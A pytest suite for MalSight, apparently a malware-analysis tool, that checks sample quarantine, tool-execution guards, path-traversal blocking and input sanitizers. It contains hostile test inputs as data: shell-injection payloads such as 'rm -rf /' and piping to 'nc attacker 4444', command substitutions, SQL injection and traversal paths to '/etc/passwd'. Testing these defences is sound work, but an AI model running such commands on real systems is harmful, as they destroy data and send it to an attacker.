"""
MalSight :: security control tests.

These assert the three controls in the security matrix, because a control that
is not tested is a control that quietly stops working.
"""
from __future__ import annotations

import os
from pathlib import Path

import pytest

from malsight.config import settings
from malsight.core import security
from malsight.core.exceptions import PathTraversalError, SecurityViolation
from malsight.core.ids import generate_sample_id, is_valid_sample_id

PE_HEADER = b"MZ" + b"\x00" * 60 + b"\x80\x00\x00\x00" + b"\x00" * 60 + b"PE\x00\x00"
SAMPLE_BYTES = PE_HEADER + b"synthetic payload bytes for testing" * 40


# ==========================================================================
# SC-1 :: defang staging
# ==========================================================================
class TestDefang:
    def test_roundtrip_is_lossless(self):
        container, method, digest = security.defang(SAMPLE_BYTES)
        assert security.refang(container) == SAMPLE_BYTES
        assert method
        assert len(digest) == 64

    def test_container_destroys_the_mz_magic(self):
        """The whole point: no loader may ever map a quarantined file."""
        container, _method, _digest = security.defang(SAMPLE_BYTES)
        assert not container.startswith(b"MZ")
        # And "MZ" must not survive at the payload offset either.
        assert b"MZ" not in container[:128]

    def test_tampering_is_detected(self):
        container, _m, _d = security.defang(SAMPLE_BYTES)
        tampered = bytearray(container)
        tampered[-1] ^= 0xFF
        with pytest.raises(Exception):
            security.refang(bytes(tampered))

    def test_truncation_is_detected(self):
        container, _m, _d = security.defang(SAMPLE_BYTES)
        with pytest.raises(Exception):
            security.refang(container[:20])

    def test_empty_input_roundtrips(self):
        container, _m, _d = security.defang(b"")
        assert security.refang(container) == b""


class TestVault:
    def test_store_and_load(self, tmp_path):
        vault = security.QuarantineVault(root=tmp_path)
        sample_id = generate_sample_id()
        record = vault.store(sample_id, SAMPLE_BYTES)

        assert record.path.suffix == ".vir"
        assert record.path.name.endswith(settings.QUARANTINE_SUFFIX)
        assert record.path.read_bytes() != SAMPLE_BYTES   # sealed on disk
        assert vault.load(sample_id) == SAMPLE_BYTES      # recoverable

    def test_rejects_malformed_sample_id(self, tmp_path):
        vault = security.QuarantineVault(root=tmp_path)
        for bad in ("../../etc/passwd", "MS-2026-xx", "", "MS-26-ABCDE",
                    "MS-2026-ABCDEF"):
            with pytest.raises(SecurityViolation):
                vault.path_for(bad)

    def test_materialize_shreds_the_temp_file(self, tmp_path):
        vault = security.QuarantineVault(root=tmp_path)
        sample_id = generate_sample_id()
        vault.store(sample_id, SAMPLE_BYTES)

        with vault.materialize(sample_id) as path:
            assert path.is_file()
            assert path.read_bytes() == SAMPLE_BYTES
            captured = path
        assert not captured.exists()
        assert not captured.parent.exists()

    def test_materialize_shreds_even_when_the_caller_raises(self, tmp_path):
        vault = security.QuarantineVault(root=tmp_path)
        sample_id = generate_sample_id()
        vault.store(sample_id, SAMPLE_BYTES)

        captured = {}
        with pytest.raises(RuntimeError):
            with vault.materialize(sample_id) as path:
                captured["path"] = path
                raise RuntimeError("tool crashed")
        assert not captured["path"].exists()


# ==========================================================================
# SC-2 :: tool execution
# ==========================================================================
class TestExecGuard:
    def test_no_shell_true_anywhere_in_the_guard(self):
        from malsight.core import exec_guard

        exec_guard.assert_no_shell_usage()

    def test_non_allowlisted_binary_is_refused(self):
        from malsight.core.exceptions import ToolUnavailableError
        from malsight.core.exec_guard import run_tool

        with pytest.raises(ToolUnavailableError):
            run_tool("cmd", ["/c", "echo", "hi"])

        with pytest.raises(ToolUnavailableError):
            run_tool("powershell", ["-c", "whoami"])

    @pytest.mark.parametrize("payload", [
        "a; rm -rf /",
        "a && whoami",
        "a | nc attacker 4444",
        "a`whoami`",
        "a$(whoami)",
        "a\nwhoami",
        "a\x00b",
        "a'; DROP TABLE samples; --",
    ])
    def test_argument_sanitizer_rejects_injection_shapes(self, payload):
        with pytest.raises(SecurityViolation):
            security.sanitize_tool_argument(payload)

    def test_argument_sanitizer_accepts_real_paths(self):
        assert security.sanitize_tool_argument(
            r"C:\Users\analyst\AppData\Local\Temp\x.vir", allow_path=True)
        assert security.sanitize_tool_argument("/usr/share/rules/a.yar",
                                               allow_path=True)
        assert security.sanitize_tool_argument("-j")

    def test_child_environment_excludes_secrets(self, monkeypatch):
        from malsight.core.exec_guard import _child_environment

        monkeypatch.setenv("ANTHROPIC_API_KEY", "sk-should-not-leak")
        monkeypatch.setenv("MALSIGHT_DEFANG_AES_KEY", "00" * 32)
        monkeypatch.setenv("AWS_SECRET_ACCESS_KEY", "also-secret")

        env = _child_environment()
        assert "ANTHROPIC_API_KEY" not in env
        assert "MALSIGHT_DEFANG_AES_KEY" not in env
        assert "AWS_SECRET_ACCESS_KEY" not in env


# ==========================================================================
# SC-3 :: storage
# ==========================================================================
class TestPathSafety:
    @pytest.mark.parametrize("parts", [
        ("..", "etc", "passwd"),
        ("..", "..", "windows", "system32"),
        ("/etc/passwd",),
        ("C:\\Windows\\System32",),
        ("\\\\server\\share",),
        ("sub\x00dir",),
    ])
    def test_traversal_is_blocked(self, parts, tmp_path):
        with pytest.raises(PathTraversalError):
            security.resolve_within(tmp_path, *parts)

    def test_legitimate_join_succeeds(self, tmp_path):
        resolved = security.resolve_within(tmp_path, "2026", "MS-2026-ABCDE.bin.vir")
        assert str(resolved).startswith(str(tmp_path.resolve()))

    def test_quarantine_is_outside_the_web_root(self):
        static_root = (Path(security.__file__).resolve().parent.parent
                       / "web" / "static").resolve()
        quarantine = settings.QUARANTINE_DIR.resolve()
        assert static_root != quarantine
        assert static_root not in quarantine.parents

    def test_writing_into_the_static_root_is_refused(self):
        static_root = (Path(security.__file__).resolve().parent.parent
                       / "web" / "static")
        with pytest.raises(SecurityViolation):
            security.assert_not_web_readable(static_root / "leak.vir")


class TestFilenameSanitizer:
    @pytest.mark.parametrize("raw,expected_absent", [
        (r"..\..\windows\system32\evil.exe", ".."),
        ("../../etc/passwd", "/"),
        ("a\x00b.exe", "\x00"),
        ("sub/dir/payload.exe", "/"),
    ])
    def test_strips_directory_and_control_characters(self, raw, expected_absent):
        cleaned = security.sanitize_filename(raw)
        assert expected_absent not in cleaned

    def test_windows_reserved_names_are_defused(self):
        assert security.sanitize_filename("CON.exe") != "CON.exe"
        assert security.sanitize_filename("LPT1.dll").startswith("_")

    def test_empty_input_has_a_fallback(self):
        assert security.sanitize_filename("") == "unnamed"
        assert security.sanitize_filename("///") == "unnamed"

    def test_long_names_are_truncated_keeping_the_extension(self):
        cleaned = security.sanitize_filename("a" * 400 + ".exe")
        assert len(cleaned) <= 160
        assert cleaned.endswith(".exe")


class TestSampleIds:
    def test_generated_ids_are_valid(self):
        for _ in range(200):
            assert is_valid_sample_id(generate_sample_id())

    @pytest.mark.parametrize("bad", [
        "", "MS-2026-", "MS-26-ABCDE", "XX-2026-ABCDE", "MS-2026-ABCDEF",
        "MS-2026-ABCD", "MS-2026-ABCDE ", "MS-2026-IOULA",   # ambiguous glyphs
        "'; DROP TABLE samples; --",
    ])
    def test_malformed_ids_are_rejected(self, bad):
        assert not is_valid_sample_id(bad)

    def test_ids_do_not_collide_easily(self):
        ids = {generate_sample_id() for _ in range(5000)}
        assert len(ids) > 4990        # 28^5 space; a few collisions are fine


def test_redact_keeps_only_a_short_prefix():
    assert security.redact("sk-ant-supersecret") == "sk-a" + "*" * 14
    assert security.redact("ab") == "**"
    assert security.redact("") == ""
